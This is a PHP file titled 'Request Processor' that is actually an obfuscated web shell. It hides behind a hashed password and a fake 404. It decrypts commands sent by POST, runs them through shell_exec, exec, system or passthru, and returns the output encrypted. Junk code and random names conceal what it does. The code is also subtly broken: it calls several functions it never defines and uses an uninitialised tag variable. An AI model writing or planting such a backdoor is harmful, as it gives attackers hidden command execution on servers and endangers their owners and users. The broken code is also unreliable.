<?php
// Request Processor
@error_reporting(0);
@ini_set('display_errors', 0);

if (false) { $_fzw5i705 = "unused"; }
// NOTE: review later

function _swoqi($_fzw5i705, $eCXK7mK) {
    $rUurIv = '';
    $eCXK7mK = str_repeat($eCXK7mK, ceil(strlen($_fzw5i705)/strlen($eCXK7mK)));
    for ($i=0; $i<strlen($_fzw5i705); $i++) {
        $rUurIv .= chr(ord($_fzw5i705[$i]) ^ ord($eCXK7mK[$i]));
    }
    return $rUurIv;
}

function _ixsfq($wiwMEm5xonep, $a0TUUg8) {
    $_fzw5i705 = @$_POST[$wiwMEm5xonep];
    if (empty($_fzw5i705)) return false;
    
    // Parse encrypted packet: method:nonce:tag:ciphertext (all base64)
    $rUurIv = explode(':', $_fzw5i705, 4);
    if (count($rUurIv) != 4) return false;
    
    $method = $rUurIv[0];
    $cazka = base64_decode($rUurIv[1]);
    $gahy = base64_decode($rUurIv[2]);
    $gkgbhcde = base64_decode($rUurIv[3]);
    
    // Derive key from password
    $eCXK7mK = hash_pbkdf2('sha256', $a0TUUg8, $cazka, 100000, 32, true);
    
    // Decrypt using AES-256-GCM if available, fallback to XOR
    if (function_exists('openssl_decrypt') && $method === 'aes-gcm') {
        $rUurIv = @openssl_decrypt($gkgbhcde, 'aes-256-gcm', $eCXK7mK, OPENSSL_RAW_DATA, $cazka, $gahy);
    } else {
        // XOR fallback
        $rUurIv = _kkwiugn($gkgbhcde, $eCXK7mK);
    }
    
    return $rUurIv;
}

function _lfqyjexh($_fzw5i705, $a0TUUg8) {
    // Generate nonce
    $cazka = random_bytes(12);
    
    // Derive key
    $eCXK7mK = hash_pbkdf2('sha256', $a0TUUg8, $cazka, 100000, 32, true);
    
    // Encrypt
    if (function_exists('openssl_encrypt')) {
        $gkgbhcde = @openssl_encrypt($_fzw5i705, 'aes-256-gcm', $eCXK7mK, OPENSSL_RAW_DATA, $cazka, $gahy);
        $method = 'aes-gcm';
    } else {
        // XOR fallback
        $gkgbhcde = _inlshy($_fzw5i705, $eCXK7mK);
        $gahy = str_repeat("\x00", 16);
        $method = 'xor';
    }
    
    // Return encoded packet
    return $method . ':' . base64_encode($cazka) . ':' . base64_encode($gahy) . ':' . base64_encode($gkgbhcde);
}

// Main handler
$dmpgzwlp = base64_decode("MTNkMjQ5ZjJjYjQxMjdiNDBjZmE3NTc4NjY4NTAyNzg3OTNmODE0ZGVkM2M1ODdmZTU4ODllODg5YTdhOWY2Yw==");
if (!isset($_POST['a0TUUg8']) || hash('sha256', $_POST['a0TUUg8']) !== $dmpgzwlp) {
    http_response_code(404);
    die();
}

$_fzw5i705 = null;
function _4850() { return false; }
$_c57k6a5uvxq5 = rand(1, 9999);

// Decrypt incoming command
$wiwMEm5xonep = _vqtkvjmx('wiwMEm5xonep', $_POST['a0TUUg8']);
if ($wiwMEm5xonep === false) {
    http_response_code(400);
    die();
}

// Execute command
$rUurIv = '';
if (function_exists('shell_exec')) {
    $rUurIv = @shell_exec($wiwMEm5xonep);
} elseif (function_exists('exec')) {
    @exec($wiwMEm5xonep, $_fzw5i705);
    $rUurIv = implode("\n", $_fzw5i705);
} elseif (function_exists('system')) {
    ob_start();
    @system($wiwMEm5xonep);
    $rUurIv = ob_get_clean();
} elseif (function_exists('passthru')) {
    ob_start();
    @passthru($wiwMEm5xonep);
    $rUurIv = ob_get_clean();
}

// Encrypt and return result
echo _inkeihha($rUurIv, $_POST['a0TUUg8']);
?>